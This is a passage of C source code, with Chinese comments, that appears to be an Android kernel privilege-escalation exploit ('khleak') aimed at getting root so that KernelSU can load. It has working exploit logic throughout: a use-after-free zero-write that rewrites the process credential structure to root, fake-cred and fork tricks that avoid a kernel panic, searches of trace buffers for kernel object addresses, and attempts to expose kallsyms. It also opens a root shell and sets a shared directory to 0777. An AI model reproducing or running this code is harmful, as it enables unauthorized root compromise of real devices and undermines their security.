	if (syscall(SYS_capget, &hdr, dat) == 0)
		effective = ((uint64_t)dat[1].effective << 32) |
			    dat[0].effective;

	LOG("[caps] capset 后 effective=0x%llx ambient_raised=%d",
	    (unsigned long long)effective, raised_amb);

	return effective ? 0 : -1;
}

/*
 * plant_open_perms -- 把指定路径 chmod 0777。
 *
 * ###############################################################
 * #  ⚠ 不推荐 · 实测在部分机型上会报 ENOENT                     #
 * #                                                             #
 * #  用户实测：对 /data/local/tmp 做 chmod 直接报“找不到目录”。 #
 * #  可能原因（待查）：                                          #
 * #    - SELinux 对 shell_data_file 的 chmod 返回 ENOENT          #
 * #    - 厂商内核对 /data/local/tmp 做了额外保护                  #
 * #                                                             #
 * #  【而且根本不需要】                                          #
 * #  /data/local/tmp 是 drwxrwx--x shell:shell。                #
 * #  fsuid=0 落在 others，只有 x：                                #
 * #      ls      ❌ 需要 r                                       #
 * #      cd      ✓ 需要 x                                        #
 * #      按已知路径跑程序  ✓ 只需要 x + 文件自身权限           #
 * #                                                             #
 * #  所以：执行 /data/local/tmp/ksud 完全没问题，               #
 * #  “不能 ls” 只是无法枚举目录项，不影响功能。                #
 * #  文件名从主机侧看：adb shell ls /data/local/tmp              #
 * #  （adb shell 本身是 uid 2000 = owner，有 r）                #
 * ###############################################################
 */
int plant_open_perms(int argc, char **argv)
{
	int ok = 0;
	unsigned r, e, s, f;

	read_ids(&r, &e, &s, &f);
	if (f != 0) {
		ERR("[perm] 需要 fsuid=0（当前 %u）——先跑提权", f);
		return 1;
	}

	for (int i = 0; i < argc; i++) {
		const char *p = argv[i];
		struct stat st;
		int rc;

		if (!p || p[0] != '/')
			continue;
		if (stat(p, &st) != 0) {
			ERR("[perm] stat %s 失败 errno=%d", p, errno);
			continue;
		}

		/* 切到 owner 身份，才能 chmod */
		(void)syscall(SYS_setfsgid, (unsigned)st.st_gid);
		(void)syscall(SYS_setfsuid, (unsigned)st.st_uid);

		rc = chmod(p, 0777);
		LOG("[perm] %s owner=%u:%u mode=%04o → chmod 0777 %s", p,
		    (unsigned)st.st_uid, (unsigned)st.st_gid,
		    (unsigned)(st.st_mode & 07777),
		    rc == 0 ? "OK" : "FAIL");
		if (rc == 0)
			ok++;
		else
			ERR("[perm] chmod %s errno=%d", p, errno);

		/* 回到 root 身份 */
		(void)syscall(SYS_setfsuid, 0);
		(void)syscall(SYS_setfsgid, 0);
	}

	LOG("[perm] 完成 %d/%d", ok, argc);
	return ok ? 0 : 1;
}

/* ------------------------------------------------------------------ DAC 自查 */

/* 从 /proc/self/status 读 Gid 与 Groups */
static void read_gid_groups(gid_t *primary, gid_t *groups, int *ngroups)
{
	FILE *fp = fopen("/proc/self/status", "r");
	char line[1024];

	*primary = (gid_t)-1;
	*ngroups = 0;
	if (!fp)
		return;
	while (fgets(line, sizeof(line), fp)) {
		if (!strncmp(line, "Gid:", 4)) {
			unsigned a = 0, b = 0, c = 0, d = 0;

			if (sscanf(line + 4, "%u %u %u %u", &a, &b, &c, &d) >= 1)
				*primary = (gid_t)b;	/* 用 effective gid */
		} else if (!strncmp(line, "Groups:", 7)) {
			char *p = line + 7;

			while (*p && *ngroups < 32) {
				char *end;
				long v;

				while (*p == ' ' || *p == '\t')
					p++;
				if (*p < '0' || *p > '9')
					break;
				v = strtol(p, &end, 10);
				p = end;
				groups[(*ngroups)++] = (gid_t)v;
			}
		}
	}
	fclose(fp);
}

/* DAC 求值：返回该 inode 对当前身份的权限位（r=4 w=2 x=1） */
static int dac_eval(const struct stat *st, uid_t fsuid, gid_t fsgid,
		    const gid_t *groups, int ngroups)
{
	int shift;

	if (st->st_uid == fsuid) {
		shift = 6;
	} else if (st->st_gid == fsgid) {
		shift = 3;
	} else {
		int in = 0;

		for (int i = 0; i < ngroups; i++)
			if (groups[i] == st->st_gid) {
				in = 1;
				break;
			}
		shift = in ? 3 : 0;
	}
	return (int)((st->st_mode >> shift) & 7);
}

static const char *dac_who(const struct stat *st, uid_t fsuid, gid_t fsgid,
			   const gid_t *groups, int ngroups)
{
	if (st->st_uid == fsuid)
		return "owner";
	if (st->st_gid == fsgid)
		return "group";
	for (int i = 0; i < ngroups; i++)
		if (groups[i] == st->st_gid)
			return "supp-group";
	return "others";
}

/* 取路径的父目录 */
static void parent_of(const char *path, char *out, size_t cap)
{
	const char *slash = strrchr(path, '/');

	if (!slash || slash == path) {
		snprintf(out, cap, "/");
		return;
	}
	snprintf(out, cap, "%.*s", (int)(slash - path), path);
}

int plant_check_path(int argc, char **argv)
{
	unsigned r = 0, e = 0, s = 0, f = 0;
	gid_t primary = (gid_t)-1;
	gid_t groups[32];
	int ngroups = 0;

	read_ids(&r, &e, &s, &f);
	read_gid_groups(&primary, groups, &ngroups);

	LOG("=== check：当前身份 ===");
	LOG("uid=%u euid=%u suid=%u fsuid=%u  gid=%u  groups=%d", r, e, s,
	    f, (unsigned)primary, ngroups);
	dump_caps("check");

	if (argc <= 0) {
		ERR("用法: check PATH...");
		return 2;
	}

	for (int i = 0; i < argc; i++) {
		const char *p = argv[i];
		struct stat fs, ds;
		char dir[512];
		int dbits, fbits;
		const char *dobj, *fobj;

		if (!p || p[0] != '/')
			continue;

		LOG("");
		LOG("--- %s ---", p);

		parent_of(p, dir, sizeof(dir));
		if (stat(dir, &ds) != 0) {
			ERR("  目录 %s stat 失败 errno=%d", dir, errno);
			continue;
		}
		dbits = dac_eval(&ds, f, primary, groups, ngroups);
		dobj = dac_who(&ds, f, primary, groups, ngroups);
		LOG("  dir  %s mode=%04o uid=%u gid=%u → 你是 %s, 权限=%s%s%s",
		    dir, (unsigned)(ds.st_mode & 07777), (unsigned)ds.st_uid,
		    (unsigned)ds.st_gid, dobj, (dbits & 4) ? "r" : "-",
		    (dbits & 2) ? "w" : "-", (dbits & 1) ? "x" : "-");

		if (stat(p, &fs) != 0) {
			ERR("  文件 stat 失败 errno=%d（不存在？）", errno);
			continue;
		}
		fbits = dac_eval(&fs, f, primary, groups, ngroups);
		fobj = dac_who(&fs, f, primary, groups, ngroups);
		LOG("  file mode=%04o uid=%u gid=%u size=%lld → 你是 %s, 权限=%s%s%s",
		    (unsigned)(fs.st_mode & 07777), (unsigned)fs.st_uid,
		    (unsigned)fs.st_gid, (long long)fs.st_size, fobj,
		    (fbits & 4) ? "r" : "-", (fbits & 2) ? "w" : "-",
		    (fbits & 1) ? "x" : "-");

		/* 结论 */
		if (!(dbits & 1)) {
			ERR("  => 目录缺 x：连文件都找不到，execve 会 ENOENT/EACCES");
		} else if (!(fbits & 1)) {
			ERR("  => 文件缺 x：execve 会 EACCES（shell 会打 cannot execute）");
		} else {
			LOG("  => DAC 上可以 execve（SELinux 另算，enforce=0 就没事）");
		}
	}
	return 0;
}

/* ------------------------------------------------------------------ kallsyms 诊断 */

/*
 * ksud 的实际报错（真机日志）：
 *
 *   ksud::late_load: Detected KMI: android15-6.6
 *   Loading kernelsu.ko for KMI android15-6.6...
 *   avc: denied { write } for name="kptr_restrict" ... permissive=1
 *   Error: Failed to load kernelsu.ko
 *     0: Cannot parse kallsyms
 *     1: Operation not permitted (os error 1)
 *
 * 注意 permissive=1：SELinux 是放行的，denial 只是审计。
 * 所以卡点不是 SELinux，而是 kallsyms 拿不到真地址。
 *
 * kallsyms_show_value()（kernel/kallsyms.c）只看两件事：
 *   kptr_restrict == 0        -> 任何人可见
 *   kptr_restrict == 1        -> 需要 CAP_SYSLOG
 *   kptr_restrict == 2        -> 谁都不可见
 * 而我们的 CapBnd = 0x8000c0，没有 CAP_SYSLOG，所以
 * 写 kptr_restrict 的 sysctl 很可能直接 EPERM。
 *
 * 这个命令把三个事实一次量出来，不再靠猜。
 */
int plant_diag_kallsyms(void)
{
	char b[64];
	ssize_t n;
	int fd;

	LOG("=== kallsyms 诊断 ===");

	/* 1) 当前 kptr_restrict */
	fd = open("/proc/sys/kernel/kptr_restrict", O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		ERR("  open(kptr_restrict, RDONLY) errno=%d (%s)", errno,
		    strerror(errno));
	} else {
		memset(b, 0, sizeof(b));
		n = read(fd, b, sizeof(b) - 1);
		close(fd);
		if (n > 0) {
			b[strcspn(b, "\r\n")] = '\0';
			LOG("  kptr_restrict = %s", b);
		} else {
			ERR("  read(kptr_restrict) n=%zd errno=%d", n, errno);
		}
	}

	/* 2) 能不能写 0（这是 ksud 想做但失败的那一步） */
	fd = open("/proc/sys/kernel/kptr_restrict", O_WRONLY | O_CLOEXEC);
	if (fd < 0) {
		ERR("  open(kptr_restrict, WRONLY) errno=%d (%s)", errno,
		    strerror(errno));
	} else {
		n = write(fd, "0", 1);
		if (n < 0)
			ERR("  write(\"0\") errno=%d (%s)", errno,
			    strerror(errno));
		else
			LOG("  write(\"0\") ok (n=%zd)", n);
		close(fd);
	}

	/* 3) 回读，确认到底改没改 */
	fd = open("/proc/sys/kernel/kptr_restrict", O_RDONLY | O_CLOEXEC);
	if (fd >= 0) {
		memset(b, 0, sizeof(b));
		n = read(fd, b, sizeof(b) - 1);
		close(fd);
		if (n > 0) {
			b[strcspn(b, "\r\n")] = '\0';
			LOG("  回读 kptr_restrict = %s", b);
		}
	}

	/* 4) /proc/kallsyms 前几行：地址是真地址还是全 0 */
	fd = open("/proc/kallsyms", O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		ERR("  open(/proc/kallsyms) errno=%d (%s)", errno,
		    strerror(errno));
		return 0;
	}
	{
		FILE *fp = fdopen(fd, "r");
		int shown = 0;
		int zeroed = 0, real = 0;

		if (!fp) {
			close(fd);
			return 0;
		}
		LOG("  /proc/kallsyms 前 3 行：");
		while (shown < 3 && fgets(b, sizeof(b), fp)) {
			b[strcspn(b, "\r\n")] = '\0';
			LOG("    %.78s", b);
			if (!strncmp(b, "0000000000000000", 16))
				zeroed++;
			else
				real++;
			shown++;
		}
		fclose(fp);

		LOG("");
		if (zeroed > 0 && real == 0) {
			ERR("  判定：地址全 0 —— kallsyms 被隐藏。");
			ERR("  这就是 ksud “Cannot parse kallsyms” 的直接原因。");
			ERR("  没有 CAP_SYSLOG 时，只能想办法把 kptr_restrict 变 0。");
		} else if (real > 0) {
			LOG("  判定：拿到真地址 —— kallsyms 可用，问题在 ksud 后续步骤。");
		}
	}
	return 0;
}

/*
 * ensure_tmp_access -- 把 /data/local/tmp 改成 0777。
 *
 * ###############################################################
 * #  为什么只需要这一步                                          #
 * #                                                             #
 * #  实测 CapBnd = 0x8000c0，不含 CAP_DAC_OVERRIDE（bit 1），    #
 * #  也不含 CAP_SYS_MODULE。所以：                              #
 * #    - capabilities 绕 DAC：不可能                              #
 * #    - 靠 uid=0 硬刚 DAC：同样不可能（DAC 只看匹配类别）      #
 * #                                                             #
 * #  但【文件 owner 天然可以 chmod 自己】，我们又有 CAP_SETUID，#
 * #  所以：setfsuid(owner) → chmod 0777 → setfsuid(0)          #
 * #  这才是真正能解决问题的路径。                                #
 * #                                                             #
 * #  /data/local/tmp 是 drwxrwx--x shell:shell（0771）：        #
 * #    fsuid=0 落在 others，只有 x → ls 被拒，只能 cd          #
 * #    改成 0777 后 others 有 rwx → ls / ksud 读 ko 都正常     #
 * ###############################################################
 */
int plant_ensure_tmp_access(void)
{
	static const char *paths[] = {
		"/data/local/tmp",
		"/data/local/tmp/khleak",
	};
	unsigned r, e, s, f;
	int ok = 0;

	for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
		struct stat st;
		int rc;

		if (stat(paths[i], &st) != 0)
			continue;

		/* 切到 owner 身份（不需要 CAP_FOWNER，owner 自己就能 chmod） */
		(void)syscall(SYS_setfsgid, (unsigned)st.st_gid);
		(void)syscall(SYS_setfsuid, (unsigned)st.st_uid);

		rc = chmod(paths[i], 0777);
		if (rc == 0)
			ok++;

		/* 回到 root 身份 */
		(void)syscall(SYS_setfsuid, 0);
		(void)syscall(SYS_setfsgid, 0);
	}

	read_ids(&r, &e, &s, &f);
	LOG("[perm] /data/local/tmp → 0777 %s（fsuid 回滚到 %u）",
	    ok ? "OK" : "失败", f);
	if (ok > 0) {
		LOG("[perm] ⚠ 这是【持久】修改（data 分区），重启不恢复");
		LOG("[perm]   用完请执行：khleak restore");
	}
	return ok ? 0 : -1;
}

/*
 * plant_restore_tmp -- 把 /data/local/tmp 权限恢复为出厂值。
 *
 * ###############################################################
 * #  为什么需要这个                                              #
 * #                                                             #
 * #  ensure_tmp_access() 会把 /data/local/tmp 改成 0777，这     #
 * #  修改在 data 分区上，【重启不会恢复】。                     #
 * #                                                             #
 * #  不恢复的话，任何 App 都能读写该目录，包括【替换           #
 * #  /data/local/tmp/khleak】—— 等于留了一个可被劫持的         #
 * #  提权入口。                                                  #
 * #                                                             #
 * #  出厂值（miro）：drwxrwx--x shell:shell = 0771              #
 * ###############################################################
 */
int plant_restore_tmp(void)
{
	static const struct {
		const char *path;
		mode_t mode;
	} items[] = {
		{ "/data/local/tmp", 0771 },
		{ "/data/local/tmp/khleak", 0755 },
	};
	int ok = 0;

	for (size_t i = 0; i < sizeof(items) / sizeof(items[0]); i++) {
		struct stat st;
		int rc;

		if (stat(items[i].path, &st) != 0) {
			LOG("[restore] %s 不存在，跳过", items[i].path);
			continue;
		}

		(void)syscall(SYS_setfsgid, (unsigned)st.st_gid);
		(void)syscall(SYS_setfsuid, (unsigned)st.st_uid);
		rc = chmod(items[i].path, items[i].mode);
		(void)syscall(SYS_setfsuid, 0);
		(void)syscall(SYS_setfsgid, 0);

		LOG("[restore] %s → %04o %s（原 %04o）", items[i].path,
		    (unsigned)items[i].mode, rc == 0 ? "OK" : "失败",
		    (unsigned)(st.st_mode & 07777));
		if (rc == 0)
			ok++;
		else
			ERR("[restore] chmod %s errno=%d", items[i].path, errno);
	}

	LOG("[restore] 完成 %d 项", ok);
	return ok > 0 ? 0 : 1;
}

/*
 * root-shell：exec 之后的第二次进入。
 *
 * 参数：root-shell [--fsuid N] [--fsgid N] [--] PATH
 *
 * ###############################################################
 * #  关于 capabilities：不要再指望它                              #
 * #                                                             #
 * #  实测（miro）CapBnd = 00000000008000c0，即只有：              #
 * #      bit 6  CAP_SETGID                                      #
 * #      bit 7  CAP_SETUID                                      #
 * #      bit 23 CAP_SYS_NICE                                    #
 * #                                                             #
 * #  关键：CAP_DAC_OVERRIDE 是 bit 1，【不在 bounding set 里】。#
 * #  bounding 是内核硬上限，capset 永远无法把它加进 permitted。  #
 * #  所以 capabilities 绕 DAC 这条路彻底不通。                    #
 * #                                                             #
 * #  而 /system/bin/sh 没有 file caps，execve 后             #
 * #      P'(permitted) = F(permitted) & bounding = 0           #
 * #  又因为 Android 设了 SECURE_NOROOT，handle_privileged_root() #
 * #  也不会因为 uid==0 而把 bounding 提成 permitted。             #
 * #  这就是 Prm=0 / Eff=0 的原因。                               #
 * #                                                             #
 * #  => 只能靠【fsuid 匹配 owner】来过 DAC。                    #
 * #     /data/local/tmp  owner=2000  → 需要 fsuid=2000          #
 * #     /data/adb        owner=0     → 需要 fsuid=0            #
 * #  两者不可兼得，所以提供 --fsuid 让调用方选。                  #
 * ###############################################################
 */
int root_shell_run(int argc, char **argv)
{
	const char *path = "/system/bin/sh";
	unsigned r, e, s, f;
	char fsuid_buf[16] = "0", fsgid_buf[16] = "0";
	int want_fsuid = -1, want_fsgid = -1;
	char *envp[] = {
		"PATH=/sbin:/system/sbin:/system/bin:/system/xbin",
		"HOME=/data/local/tmp",
		"USER=root",
		"TERM=xterm-256color",
		"PS1=# ",
		NULL
	};

	/* 解析参数 */
	for (int i = 0; i < argc; i++) {
		if (!strcmp(argv[i], "--fsuid") && i + 1 < argc)
			want_fsuid = atoi(argv[++i]);
		else if (!strcmp(argv[i], "--fsgid") && i + 1 < argc)
			want_fsgid = atoi(argv[++i]);
		else if (argv[i][0] != '\0')
			path = argv[i];
	}

	read_ids(&r, &e, &s, &f);
	LOG("[caps] === root-shell：exec 后进入 ===");
	LOG("[caps] uid=%u euid=%u suid=%u fsuid=%u", r, e, s, f);
	dump_caps("进入时");

	/* 先试 capset（无害，万一某镜像 Bnd 更宽就能生效） */
	(void)raise_caps();
	dump_caps("capset 后");

	/*
	 * 【真正能解决问题的】按需切换 fsuid，让 DAC 看到匹配的 owner。
	 *
	 * 默认不动（fsuid=0，可访问 /data/adb 等 root 路径）；
	 * 要访问 /data/local/tmp 这类 shell 目录时传 --fsuid 2000。
	 *
	 * 【lagos 实测警告】execve(/system/bin/sh) 后 fsuid 回到 0：
	 * Android 的 sh 触发 secureexec（file caps / 上下文），内核把
	 * fsuid 重置回 euid。也就是说本 flag 只对【不重置】的目标有效；
	 * lagos 走 FULLCAP（CapBnd 全开）后根本不需要 fsuid 把戏，
	 * CAP_DAC_OVERRIDE 直接过 DAC。保留 flag 只为兼容 miro 路径。
	 */
	if (want_fsuid >= 0 || want_fsgid >= 0) {
		if (want_fsgid >= 0)
			(void)syscall(SYS_setfsgid, want_fsgid);
		if (want_fsuid >= 0)
			(void)syscall(SYS_setfsuid, want_fsuid);
		read_ids(&r, &e, &s, &f);
		LOG("[caps] 已切 fsuid=%u fsgid（目标 owner 匹配）", f);
	}

	/* 把当前 fsuid 传下去，方便 shell 里知道自己是哪种身份 */
	snprintf(fsuid_buf, sizeof(fsuid_buf), "%u", f);
	snprintf(fsgid_buf, sizeof(fsgid_buf), "%u", f);
	(void)fsuid_buf;
	(void)fsgid_buf;

	LOG("[caps] execve(%s)", path);
	{
		char *tgt_argv[] = { (char *)path, NULL };

		execve(path, tgt_argv, envp);
	}
	ERR("[caps] execve(%s) 失败 errno=%d", path, errno);
	return 1;
}

/*
 * cred 提权：把【真 cred 对象】的 id 字段写成 0。
 *
 * 【为什么不用伪造 cred 对象】（task->cred 指向 socket 页里的假 cred）：
 *   假 cred 的生命周期绑在 socket 页上。页一旦释放（进程退出 / 软重启），
 *   task->cred 就成了悬空指针，后续任何 put_cred() 都会
 *   kernel BUG at kernel/cred.c —— 这正是 xring §13 记录的隐患，
 *   也是它们必须让 plant 常驻、只能靠重启清场的原因。
 *   这与「软重启后消失、不留隐患」的要求直接冲突。
 *
 * 【本实现】cred 对象本身完全合法：
 *   - refcount / security blob / user_ns / ucounts 一律不动
 *   - 只把 8 个 id 字段写成 0
 *   - 软重启后进程消失，cred 正常释放，无悬空指针，不需常驻
 *
 * 原语：已验证的 rb_erase 零写（node[0]=0 -> *(node[2]) = 0，8 字节）。
 * 只需 3 个槽就能覆盖全部 8 个 id：
 *   cred+0x08 : uid, gid
 *   cred+0x18 : euid, egid
 *   cred+0x20 : fsuid, fsgid
 * （0x10 的 suid/sgid 不参与权限判断，跳过）
 *
 * capabilities 不需要改：uid 变成 0 后，execve 新程序时
 * cap_bprm_creds_from_file() 会因 root 身份重新授予 full caps。
 */
/* 某个槽位是否已经归零 */
static int slot_ok(unsigned k, unsigned r, unsigned e, unsigned s, unsigned f)
{
	(void)s;
	switch (k) {
	case 0:
		return r == 0;	/* uid/gid */
	case 1:
		return e == 0;	/* euid/egid */
	default:
		return f == 0;	/* fsuid/fsgid */
	}
}

/*
 * 把 fsuid/fsgid 归零——用 setfsuid 而不是继续写 cred+0x20。
 *
 * ###############################################################
 * #  为什么这一条能救回来                                        #
 * #                                                             #
 * #  cred+0x20（fsuid/fsgid）经常抢不到窗口，而 fsuid 才是       #
 * #  【文件访问】真正用的 id。fsuid 不归零就会看到：              #
 * #      uid=0(root)            ← id 看着完全正常                #
 * #      cd /data/local/tmp     ← 成功（只需 x）                  #
 * #      ls                     ← Permission denied（需要 r）    #
 * #                                                             #
 * #  setfsuid 的权限规则是：                                            #
 * #     新 fsuid 必须 ∈ {uid, euid, suid, fsuid}，或者有 CAP_SETUID。#
 * #  我们 uid 已经是 0，所以 setfsuid(0) 无条件成功。             #
 * #  （setresuid(0,0,0) 则会失败——suid 还是 2000，改它需要       #
 * #   CAP_SETUID，而写 cred 拿不到 cap。）                        #
 * ###############################################################
 */
static void normalize_fsuid(void)
{
	unsigned r, e, s, f;

	read_ids(&r, &e, &s, &f);
	if (f == 0)
		return;

	/* 两次调用：第一次也许只是 "设置成功但返回旧值" */
	(void)syscall(SYS_setfsgid, 0);
	(void)syscall(SYS_setfsuid, 0);
	(void)syscall(SYS_setfsgid, 0);
	(void)syscall(SYS_setfsuid, 0);

	read_ids(&r, &e, &s, &f);
	if (f == 0)
		LOG("[cred] setfsuid(0) 生效：fsuid 已归零");
	else
		ERR("[cred] setfsuid(0) 未生效，fsuid 仍为 %u", f);
}

/*
 * ################################################################
 * #  一轮就够：uid/gid 写零 + setresuid/setresgid 补齐其余 id      #
 * ################################################################
 *
 * 【为什么原来要三轮】
 *   rb_erase 零写原语只写 8 字节，而 cred 里三组 id 不连续：
 *       +0x08 uid,gid   +0x18 euid,egid   +0x20 fsuid,fsgid
 *   所以早期实现写了三轮（每轮都得抢到一次窗口）。
 *
 * 【为什么其实一轮就够】
 *   uid 一旦为 0，内核就允许 setresuid(0,0,0)：
 *   kernel/sys.c __sys_setresuid 的非特权检查是
 *       新值必须 ∈ {old->uid, old->suid, old->euid}
 *   此时集合是 {0, 2000, 2000}，三个 0 全部命中 old->uid=0，
 *   所以无需 CAP_SETUID 也能成功。
 *
 *   而 setresuid 成功后会做：
 *       new->uid = new->euid = new->suid = 0
 *       new->fsuid = new->euid = 0      ← fsuid 跟着归零
 *   setresgid 同理（gid 也在 +0x08 那个字里）。
 *
 * 【收益】
 *   单轮命中率 ~50% 时：
 *     3 轮全成 ≈ 12.5%    ← 旧设计
 *     1 轮全成 ≈ 50%      ← 现在
 *   直接回到 3 个槽再 ×4。
 *
 * 返回 0 = 所有 id 都归零；非 0 = 还需要补写 cred 槽位。
 */
static int finish_ids_via_syscalls(void)
{
	unsigned r, e, s, f;

	read_ids(&r, &e, &s, &f);
	if (r != 0)
		return -1;	/* 连 uid 都没归零，没资格调 setresuid */

	/* gid 先做：两者互不影响，但统一顺序便于看日志 */
	(void)syscall(SYS_setresgid, 0, 0, 0);
	(void)syscall(SYS_setresuid, 0, 0, 0);

	read_ids(&r, &e, &s, &f);
	LOG("[cred] setresuid/setresgid(0,0,0) → uid=%u euid=%u suid=%u fsuid=%u",
	    r, e, s, f);

	if (e == 0 && s == 0 && f == 0 && r == 0) {
		LOG("[cred] === 一轮写零 + 系统调用已补齐全部 id ===");
		return 0;
	}
	return -1;
}

/* ------------------------------------------------------------------ holder */

/*
 * ###############################################################
 * #  为什么必须用 holder 子进程                                 #
 * #                                                             #
 * #  commit_creds() 第一行就是 BUG_ON(task->cred != task->real_cred)。#
 * #                                                             #
 * #  UAF 只改 task->cred，real_cred 仍是真 cred，所以【被改的那个#
 * #  进程自己】绝对不能调 setresuid/setgroups —— 一调就 panic。  #
 * #                                                             #
 * #  解法（照抄 xring）：                                        #
 * #   1. 主进程 fork 出 holder，UAF 把 holder 的 task->cred      #
 * #      换成假 cred（task->real_cred 仍是真的）               #
 * #   2. holder 再 fork 孙子：fork 时 cred/real_cred 都指向    #
 * #      同一对象，两者相等，commit_creds 的 BUG_ON 不再触发  #
 * #   3. 孙子 setresuid(0,0,0) → prepare_creds 分配真 cred_jar  #
 * #      对象 → memcpy 把假 cred 的全部字段（含 FULLCAP）复制  #
 * #      过去 → commit_creds 安装                                #
 * #   4. 孙子 exec 自己进 rootd（重建 mm，丢掉 fake 页引用）    #
 * #                                                             #
 * #  【为什么 g_task 是 holder 的】                              #
 * #  holder 是 fork 出来的，它的 task_struct 在父进程里的      #
 * #  copy_process() 分配，trace 里记的 pid 是【父进程】。         #
 * #  所以扫 kmem_cache_alloc 时用“当前 pid + 4800 字节”过滤。   #
 * ###############################################################
 */
static int g_hw[2] = { -1, -1 };	/* 主 → holder: wake */
static int g_hr[2] = { -1, -1 };	/* holder → 主: report */
static pid_t g_holder = -1;
static int g_holder_exited;
static int g_holder_real;

/* 前向声明（定义在文件后面，holder_fn 与 plant_fake_creds 都要用） */
static void close_extra_fds_keep_stream(void);
static void close_all_stream_fds(void);

/*
 * 扫 raw trace（非阻塞），按 call_site + 字节数 + 记录 pid 抽 ptr。
 *
 * 记录布局：
 *   +0x00 trace_entry(8)  +0x08 call_site  +0x10 ptr
 *   +0x18 bytes_req        +0x20 bytes_alloc
 * 记录头前 4 字节是 pid。
 */
static int collect_site_sz(uint64_t site, uint64_t bytes, uint64_t *out,
			   int cap, pid_t want_pid)
{
	uint8_t *buf;
	int total = 0;
	int ncpu = cpu_count();

	buf = malloc(4U << 20);
	if (!buf)
		return 0;

	for (int cpu = 0; cpu < ncpu && total < cap; cpu++) {
		char path[128];
		size_t used = 0;
		int fd;

		snprintf(path, sizeof(path),
			 MIRO_TRACE_ROOT "/per_cpu/cpu%d/trace_pipe_raw", cpu);
		fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
		if (fd < 0)
			continue;
		for (;;) {
			ssize_t n = read(fd, buf + used,
					 (4U << 20) - used);

			if (n <= 0)
				break;
			used += (size_t)n;
			if (used + 65536 >= (4U << 20))
				break;
		}
		close(fd);

		for (size_t i = 0; i + 40 <= used; i++) {
			uint64_t s, ptr, r16, r24;
			int rec_pid = 0;

			memcpy(&s, buf + i, 8);
			if (s != site)
				continue;
			memcpy(&ptr, buf + i + 8, 8);
			memcpy(&r16, buf + i + 16, 8);
			memcpy(&r24, buf + i + 24, 8);
			if (i >= 4)
				memcpy(&rec_pid, buf + i - 4, 4);
			if (want_pid > 0 && rec_pid != (int)want_pid)
				continue;
			if (r16 != bytes && r24 != bytes)
				continue;
			if (!is_kptr(ptr))
				continue;
			if (total < cap)
				out[total++] = ptr;
		}
	}
	free(buf);
	return total;
}

/*
 * 扫 raw trace，按“字节数 + 记录 pid + 对象对齐”抽 task_struct，
 * 【不认 call_site】。
 *
 * 【为什么需要它】
 * copy_process 里 task_struct 有两条分配支路（dup_task_struct 被内联）：
 *     node == NUMA_NO_NODE -> alloc_task_struct()      -> kmem_cache_alloc
 *     else                 -> alloc_task_struct_node() -> kmem_cache_alloc_node
 * 两条支路的 _RET_IP_ 不同，触发的 tracepoint 也不同。
 * profile 里不可能两条都记，一旦实际走的是没记的那条，collect_site_sz
 * 就永远 0 命中，而日志只显示“候选=0”，看不出是被哪条坑的。
 *
 * 这里的判据比 call_site 更本质（两者可以互相校验）：
 *   ① bytes_req == bytes_alloc == sizeof(task_struct)
 *   ② 记录里的 pid == 我们自己（fork 的分配发生在【父进程】上下文）
 *   ③ ptr 在 task_struct slab 内的偏移是 sizeof(task_struct) 的倍数
 *
 * site_seen 非 NULL 时回填第一条命中记录的 call_site；
 * 调用方据此打出“真实偏移 = call_site - copy_process”，
 * 下次就能把对的值写进 profile，而不是继续猜。
 */
static int collect_by_size(uint64_t bytes, uint64_t *out, int cap,
			   pid_t want_pid, uint64_t *site_seen)
{
	uint8_t *buf;
	uint64_t mask = (uint64_t)(MIRO_TASK_SLAB_SIZE - 1);
	int total = 0;
	int ncpu = cpu_count();

	if (site_seen)
		*site_seen = 0;
	if (!bytes)
		return 0;

	buf = malloc(4U << 20);
	if (!buf)
		return 0;

	for (int cpu = 0; cpu < ncpu && total < cap; cpu++) {
		char path[128];
		size_t used = 0;
		int fd;

		snprintf(path, sizeof(path),
			 MIRO_TRACE_ROOT "/per_cpu/cpu%d/trace_pipe_raw", cpu);
		fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
		if (fd < 0)
			continue;
		for (;;) {
			ssize_t n = read(fd, buf + used,
					 (4U << 20) - used);

			if (n <= 0)
				break;
			used += (size_t)n;
			if (used + 65536 >= (4U << 20))
				break;
		}
		close(fd);

		/*
		 * 逐字节扫：先看 bytes_req / bytes_alloc，两者都等于目标尺寸
		 * 才认为命中了记录里的那一对字段。比先找 call_site 宽——
		 * 哪怕两条支路的地址都不对，这里也能扫到。
		 */
		for (size_t i = 0; i + 40 <= used; i++) {
			uint64_t cs, ptr, req, alloc, off;
			int rec_pid = 0;

			memcpy(&req, buf + i + 16, 8);
			if (req != bytes)
				continue;
			memcpy(&alloc, buf + i + 24, 8);
			if (alloc != bytes)
				continue;
			memcpy(&ptr, buf + i + 8, 8);
			if (!is_kptr(ptr))
				continue;
			off = (ptr - MIRO_LINEAR_BASE) & mask;
			if (off % bytes)
				continue;
			if (want_pid > 0) {
				if (i >= 4)
					memcpy(&rec_pid, buf + i - 4, 4);
				if (rec_pid != (int)want_pid)
					continue;
			}
			memcpy(&cs, buf + i, 8);
			if (site_seen && !*site_seen)
				*site_seen = cs;
			if (total < cap)
				out[total++] = ptr;
		}
	}
	free(buf);
	return total;
}

/*
 * 孙子进程的真凭据续期。
 *
 * 用 setresuid/setresgid 而不是 setgroups：
 * xring 实测 setgroups 的 prepare_creds 会在本内核上 page fault。
 * setresuid 也走 prepare_creds/commit_creds，但不碰 group_info 链。
 */
static int renew_real_cred(void)
{
	struct kh_cap_hdr hdr;
	struct kh_cap_data dat[2];
	uint64_t got;

	if (syscall(SYS_setresgid, 0, 0, 0)) {
		ERR("[renew] setresgid errno=%d", errno);
		return -1;
	}
	if (syscall(SYS_setresuid, 0, 0, 0)) {
		ERR("[renew] setresuid errno=%d", errno);
		return -1;
	}

	memset(&hdr, 0, sizeof(hdr));
	memset(dat, 0, sizeof(dat));
	hdr.version = KH_CAP_VERSION_3;
	if (syscall(SYS_capget, &hdr, dat)) {
		ERR("[renew] capget errno=%d", errno);
		return -1;
	}
	got = ((uint64_t)dat[1].effective << 32) | dat[0].effective;

	if (getuid() != 0 || geteuid() != 0 || getgid() != 0 ||
	    getegid() != 0 || (got & UINT64_C(0xffffffff)) !=
				      UINT64_C(0xffffffff)) {
		ERR("[renew] 验证失败 uid=%u euid=%u gid=%u egid=%u cap=0x%llx",
		    (unsigned)getuid(), (unsigned)geteuid(),
